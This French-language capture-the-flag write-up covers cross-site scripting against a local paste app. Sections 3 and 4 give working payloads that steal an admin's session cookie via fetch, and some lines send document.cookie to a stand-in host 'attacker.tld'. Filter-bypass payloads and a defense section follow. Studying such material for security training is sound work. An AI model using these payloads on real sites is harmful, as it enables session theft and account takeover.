# Le Parchemin Partagé — Cross-Site Scripting (XSS)

Challenge cible : **http://localhost:5002/** (SecurePaste). `/paste/<id>` affiche le contenu brut, `/search?q=` réfléchit `q`, un bot admin relit les pastes signalés.

## Résumé

Le navigateur de la victime exécute n'importe quel JavaScript présent dans le HTML de la page — s'il vient d'un site légitime, il hérite de sa confiance : accès à ses cookies, son DOM, ses requêtes authentifiées. Une XSS, c'est faire accepter au site d'afficher TON script comme si c'était le sien, pour qu'il s'exécute dans le navigateur de quelqu'un d'autre.

## Sous-types

### Réfléchi
Le payload vient de l'URL ou d'un paramètre de requête et ressort immédiatement, tel quel, dans la réponse HTML (`/search?q=<script>...`). Il faut faire cliquer la victime sur un lien piégé — n'atteint jamais de base de données.

### Stocké (persistant)
Le payload est sauvegardé côté serveur (un commentaire, un paste, un profil) et s'exécute pour **chaque** visiteur qui consulte la page, sans qu'elle n'ait rien cliqué de spécial. Le plus dangereux : une seule injection touche tout le monde, y compris un administrateur.

### DOM-based
Le payload n'atteint jamais le serveur : du JavaScript côté client lit une source non fiable (`location.hash`, `document.referrer`) et l'insère dans le DOM via un puits dangereux (`innerHTML`, `eval`) sans passer par le backend. Invisible pour un scanner qui n'examine que les réponses serveur.

### Blind XSS
Une variante du stocké où l'exécution a lieu dans une interface que l'attaquant ne voit jamais directement (un panneau d'admin, un outil de support interne, un dashboard de logs). On ne sait pas si le payload a marché sans un canal d'exfiltration (comme `/collect` ici) : c'est exactement le scénario de ce challenge.

### Mutation XSS (mXSS)
Un payload qui semble sûr après un premier passage de sanitization, mais que le moteur de rendu HTML du navigateur "corrige" ou réinterprète ensuite d'une façon qui réintroduit du code exécutable. Rare, vise des sanitizers imparfaits (anciennes versions de DOMPurify, etc.).

## 1. Identifier / confirmer

```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><script>alert(1)</script>
```

Teste sur `/search?q=` :

```bash
curl -s "http://localhost:5002/search?q=<script>alert(1)</script>" | grep -i script
```

Si le payload ressort tel quel (non échappé en `&lt;script&gt;`) → vulnérable.

## 2. XSS réfléchi — payload direct

```
http://localhost:5002/search?q=<script>alert(document.domain)</script>
```

Utile pour un phishing ciblé (lien envoyé à une victime), mais ici pas de victime réelle : sert surtout à prouver la vulnérabilité.

## 3. XSS stocké — voler le cookie de l'admin (le vrai objectif ici)

1. Crée un paste avec ce contenu :

```html
<script>fetch('/collect?c='+encodeURIComponent(document.cookie))</script>
```

2. Note l'id du paste renvoyé, puis signale-le à l'admin (bouton "Signaler" après création, ou directement) :

```bash
curl -s http://localhost:5002/paste -d "title=test" -d "content=<script>fetch('/collect?c='+encodeURIComponent(document.cookie))</script>" 
curl -s http://localhost:5002/report -d "paste_id=<ID_DU_PASTE>"
```

3. Le bot admin (service séparé, vrai navigateur) visite le paste dans les secondes qui suivent, exécute le script, et envoie son cookie à `/collect` (qui fait ici office de "serveur attaquant" — en situation réelle tu utiliserais ton propre serveur, par ex. `python3 -m http.server`, ou un service comme webhook.site).

4. Regarde le résultat :

```bash
curl -s http://localhost:5002/leaks
```

Le flag est dans la valeur du cookie exfiltré.

## 4. Payloads utiles en pratique

```html
<script>fetch('http://attacker.tld/x?c='+document.cookie)</script>
<img src="x" onerror="fetch('/collect?c='+document.cookie)">
<script>new Image().src='/collect?c='+document.cookie</script>
<script>document.location='http://attacker.tld/?c='+document.cookie</script>
```

## 5. Contournement de filtres simples

```html
<ScRiPt>alert(1)</sCrIpT>              <!-- casse mélangée -->
<svg/onload=alert(1)>                  <!-- sans espace -->
<img src=x onerror=alert`1`>           <!-- backticks au lieu de parenthèses -->
<body onload=alert(1)>
javascript:alert(1)                    <!-- dans un attribut href -->
```

## 6. Outils

```bash
# XSStrike (scanner XSS automatique)
xsstrike -u "http://localhost:5002/search?q=test"

# Vérifier rapidement si un payload passe à travers plusieurs encodages
python3 -c "import urllib.parse; print(urllib.parse.quote('<script>alert(1)</script>'))"
```

## Défense

- Échapper systématiquement à l'affichage — la correction du challenge serait simplement de ne jamais désactiver l'échappement automatique :

```jinja
{# vulnérable : {{ content | safe }} #}
{{ content }}  {# Jinja2 échappe par défaut #}
```

- `Content-Security-Policy` restrictive (`script-src 'self'`) : même en cas d'oubli d'échappement, bloque l'exécution de scripts injectés.
- Cookies de session en `HttpOnly` (inaccessibles à `document.cookie`, donc involables par ce type d'exfiltration) + `SameSite=Strict/Lax`.
- Sanitizer dédié (DOMPurify côté client, Bleach côté Python) si du HTML riche doit vraiment être autorisé (un éditeur de texte, par ex.) — jamais une liste noire de mots-clés faite maison.
